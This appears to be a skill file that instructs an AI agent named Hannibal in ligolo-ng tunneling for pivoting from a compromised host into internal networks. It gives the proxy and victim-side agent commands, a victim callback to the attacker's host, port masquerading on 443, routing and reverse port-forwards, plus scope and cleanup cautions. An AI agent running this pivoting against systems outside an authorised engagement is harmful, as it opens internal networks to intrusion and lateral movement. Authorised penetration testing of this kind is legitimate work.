---
name: ligolo-ng
description: Use this skill whenever a task involves tunneling or pivoting into an internal network through a compromised host — reaching a subnet that is only routable from the foothold, setting up a TUN-based tunnel instead of proxychains/SOCKS, double-pivoting, or reverse port-forwarding a service back to the attacker. Trigger on phrases like "pivot into the internal network", "tunnel to the 192.168.x subnet", "no proxychains", "reach hosts behind the foothold", "set up ligolo", "add a route through the agent", "reverse port forward", or any mention of ligolo-ng / ligolo-proxy / ligolo-agent. Proxy runs on the attacker; agent runs on the compromised host.
mitre_attack: [T1572, T1090.001, T1095]
---

# Ligolo-ng

## What It Is

Ligolo-ng is a fast, lightweight **tunneling / pivoting** tool. It establishes a reverse TCP/TLS connection from a compromised host and exposes that host's reachable networks through a **TUN interface** on the attacker box — so you reach the internal subnet by adding a normal host route, and run tools (nmap, crackmapexec, evil-winrm) **directly, without proxychains or SOCKS**. Two binaries: `ligolo-proxy` (attacker/C2, what Hannibal launches) and `ligolo-agent` (runs on the victim).

**Check installed:** `ligolo-proxy --help` / `which ligolo-proxy ligolo-agent`.
**Privilege:** root on the attacker to create the TUN interface and add routes; the agent runs as whatever user the foothold gives you.

---

## How It Works

1. **Create the TUN interface** (attacker, one-time): `sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up`.
2. **Start the proxy** (attacker C2): `ligolo-proxy -selfcert` — listens on **11601** and drops you into an interactive console.
3. **Run the agent on the target**: deliver `ligolo-agent` to the compromised host and run `ligolo-agent -connect <attacker>:11601 -ignore-cert`. It calls back and appears in the proxy console.
4. **Select and start the session**: in the console, `session` → pick the agent, `ifconfig` to see its reachable networks, then `start` to activate the tunnel.
5. **Add the route** (attacker): `sudo ip route add <internal_subnet> dev ligolo`. Now packets to that subnet traverse the tunnel.
6. **Operate normally**: point any tool straight at internal hosts — no proxychains. `listener_add` sets up reverse port-forwards back through the agent when you need the victim to reach *you*.

**Default behavior:** no traffic flows until an agent connects, a session is `start`ed, and the host route is added.

---

## Agent Integration — Hannibal

- **Invoke:** `ligolo-proxy` is a long-running interactive console started here. The agent is a **separate binary you deploy to the victim** (Linux/Windows/macOS builds) — Hannibal does not run the agent side.
- **Active + long-running infrastructure:** this stands up a network path, not a one-shot command. Budget for setup, the agent callback, and teardown.
- **Privileges:** TUN creation and `ip route add` need root on the attacker; do the one-time `ip tuntap` setup before starting the proxy.
- **Scope — this is powerful.** An active tunnel exposes an entire internal network to the attacker host. Keep it strictly within engagement scope and only route subnets that are in-scope.
- **Readiness / nothing-found:** the proxy is ready once it binds 11601; whether an agent joins depends on the victim running it and egress being allowed. No agent = the callback was blocked (egress filtering, wrong address), not a proxy fault.
- **Cleanup (important):** remove the route (`sudo ip route del <subnet> dev ligolo`), stop the session, kill the agent on the victim, and shut the proxy. Leaving a tunnel or agent behind is a serious liability.
- **Chain from / to:** a foothold/shell (penelope, msf) lands and runs the agent; once the tunnel is up, recon and lateral-movement tools (nmap, crackmapexec, bloodyAD, impacket) run straight over it.

---

## Decision Tree — Pick Your Command

| Goal | Action |
|------|--------|
| Prepare the tunnel device (once) | `sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up` |
| Start the C2 proxy | `ligolo-proxy -selfcert` (listens 11601) |
| Masquerade the listener port | `ligolo-proxy -selfcert -laddr 0.0.0.0:443` |
| Land on the victim (run there) | `ligolo-agent -connect <attacker>:11601 -ignore-cert` |
| See / pick connected agents | console → `session` |
| See the agent's reachable nets | console → `ifconfig` |
| Activate the tunnel | console → `start` |
| Route a subnet through it | `sudo ip route add 192.168.50.0/24 dev ligolo` |
| Reverse port-forward to attacker | console → `listener_add` |
| Tear down | `start`→stop, `ip route del …`, kill agent, exit proxy |

---

## Key Options

- **proxy:** `-selfcert` (self-signed TLS; pairs with agent `-ignore-cert`), `-laddr <ip:port>` (listener address, default `:11601`).
- **agent:** `-connect <host:port>` (proxy address), `-ignore-cert` (accept self-signed), `-retry` (reconnect loop).
- **console verbs:** `session`, `ifconfig`, `start`, `listener_add`, `listener_list`.

---

## Output

Interactive proxy console. Agent callbacks and session/tunnel state print in the console; `ifconfig` lists the agent's networks. Once `start` + the host route are in place, there is no further ligolo output — the proof is that your other tools now reach the internal subnet.

---

## Caveats

- **Two binaries, two sides** — don't try to "run" the agent from the attacker box; deliver it to the victim.
- **Root-gated** steps: TUN creation and routing. Do them before expecting traffic to flow.
- **Self-signed by default** — `-selfcert` on the proxy must be matched by `-ignore-cert` on the agent, or the handshake fails.
- A live tunnel is high-impact and high-noise — scope tightly and tear it down completely.
